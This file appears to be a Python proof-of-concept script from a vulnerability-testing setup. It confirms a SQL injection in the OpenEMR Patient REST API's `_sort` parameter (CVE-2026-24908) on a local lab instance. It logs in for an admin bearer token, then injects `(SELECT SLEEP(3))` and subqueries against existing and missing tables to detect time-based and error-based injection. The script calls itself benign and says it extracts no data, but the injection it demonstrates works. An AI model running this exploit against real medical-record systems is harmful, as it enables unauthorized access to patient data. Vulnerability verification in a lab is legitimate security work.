#!/usr/bin/env python3
"""
CVE-2026-24908 - OpenEMR < 8.0.0 Patient REST API SQL injection via _sort (benign confirm)

The Patient REST API uses the user-supplied `_sort` field name directly in the ORDER BY clause
without identifier validation/escaping, so arbitrary SQL can be injected. Two BENIGN oracles are
used; neither extracts or changes any data:

  1. Time-based: `_sort=(SELECT SLEEP(3))` delays the response versus `_sort=lname`.
  2. Error differential: a subquery on an existing table is accepted, while the same subquery on
     a non-existent table makes the statement fail. Only a database that parses `_sort` as SQL
     can tell the two apart.

Oracle 2 was added because the time-based probe alone can miss: the database may skip evaluating
ORDER BY when patient_data has 0 or 1 rows, so SLEEP never fires. Table names are resolved
regardless of row count.

NOTE: the row-count cause is a hypothesis (the failure log held no probe output), and this
revision has not been run against the lab. The [proof] lines print what is needed to check it.

Routed to 8081 (7.0.4.0, < 8.0.0). Uses the authorization_code bearer helper (playwright venv).
"""
import os, sys, time
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer

BOGUS_TABLE = "amndr_no_such_tbl_x7"
SQL_ERRORS = ("sql statement failed", "sqlstate", "error in your sql syntax", "doesn't exist")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8081")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    r = get_bearer(a.target, a.user, a.password, scope="openid offline_access api:oemr user/patient.read")
    if not r["ok"]:
        print("[-] bearer failed:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}

    def timed(sortval):
        t = time.time()
        resp = requests.get(a.target + "/apis/default/api/patient", headers=h,
                            params={"_sort": sortval}, verify=False, timeout=60)
        return time.time() - t, resp.status_code, resp.text

    def sql_failed(code, body):
        return code >= 500 or any(m in body.lower() for m in SQL_ERRORS)

    base_t, base_c, base_b = timed("lname")
    if base_c != 200 or sql_failed(base_c, base_b):
        # Without a healthy baseline neither oracle means anything.
        print(f"[-] baseline _sort=lname unusable (http {base_c}, {len(base_b)} bytes)")
        print("[-] not confirmed"); return 2

    # Oracle 1: time-based
    inj_t, inj_c, _ = timed("(SELECT SLEEP(3))")
    delta = inj_t - base_t
    print(f"[proof] _sort=lname -> {base_t:.2f}s (http {base_c}); "
          f"_sort=(SELECT SLEEP(3)) -> {inj_t:.2f}s (http {inj_c}); delta={delta:.2f}s")
    if delta >= 2.5:
        print("[+] CVE-2026-24908 CONFIRMED - _sort is injected into ORDER BY unsanitized; a "
              "benign SELECT SLEEP delayed the response (time-based SQLi). No data read or changed.")
        return 0

    # Oracle 2: identical subqueries that differ only in whether the table exists
    good = "(SELECT 1 FROM patient_data LIMIT 1)"
    bad = f"(SELECT 1 FROM {BOGUS_TABLE} LIMIT 1)"
    _, good_c, good_b = timed(good)
    _, bad_c, bad_b = timed(bad)
    _, again_c, again_b = timed(good)  # repeat, to rule out a transient server error
    good_ok = (good_c == 200 and not sql_failed(good_c, good_b)
               and again_c == 200 and not sql_failed(again_c, again_b))
    bad_failed = sql_failed(bad_c, bad_b)
    print(f"[proof] _sort={good} -> http {good_c}, repeat http {again_c}; "
          f"_sort={bad} -> http {bad_c} (sql_failed={bad_failed})")
    if good_ok and bad_failed:
        print("[+] CVE-2026-24908 CONFIRMED - _sort is injected into ORDER BY unsanitized; a "
              "subquery on an existing table is accepted while the same subquery on a missing "
              "table fails (error-based SQLi). No data extracted or changed.")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
